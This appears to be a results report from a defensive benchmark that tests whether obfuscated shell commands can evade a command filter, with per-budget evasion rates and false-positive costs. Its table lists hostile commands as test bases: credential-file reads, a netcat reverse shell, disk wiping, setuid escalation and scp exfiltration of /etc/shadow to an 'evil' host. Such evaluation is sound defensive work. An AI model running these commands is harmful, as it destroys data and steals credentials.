# Adaptive black-box evasion (query-limited)

11 attack bases that are denied when plain (of 32); budget 2000 random compositions each; seed 1. An evasion counts only if bash would still execute exactly the same argv (sandbox-verified).

| queries allowed | bases evaded | share |
|---|---|---|
| 1 | 0 / 11 | 0.0% |
| 10 | 0 / 11 | 0.0% |
| 100 | 0 / 11 | 0.0% |
| 500 | 0 / 11 | 0.0% |
| 1000 | 0 / 11 | 0.0% |
| 2000 | 0 / 11 | 0.0% |

Cost on benign commands. Plain: 0 of 32 denied. Statically obfuscated (quotes, IFS, empty, ANSI-C, path, wrapper, chain; 1920 variants): 903 denied (47.0%). Flags: --mode hybrid --allowlist bench/allowlist_benign.txt.

Allowed candidates seen: 6; of those, 6 changed what bash runs (not an evasion), 0 could not be verified by the sandbox (not counted as evasions).

| base | outcome | queries | techniques of the first verified evasion |
|---|---|---|---|
| `cat /etc/shadow` | held | 2000 |  |
| `cat /etc/passwd` | held | 2000 |  |
| `cat ~/.ssh/id_rsa` | held | 2000 |  |
| `nc -e /bin/sh 10.0.0.5 4444` | held | 2000 |  |
| `chmod 777 /etc/passwd` | held | 2000 |  |
| `chmod u+s /bin/bash` | held | 2000 |  |
| `dd if=/dev/zero of=/dev/sda` | held | 2000 |  |
| `mkfs.ext4 /dev/sda1` | held | 2000 |  |
| `crontab -r` | held | 2000 |  |
| `scp /etc/shadow evil@10.0.0.5:` | held | 2000 |  |
| `printenv AWS_SECRET_ACCESS_KEY` | held | 2000 |  |
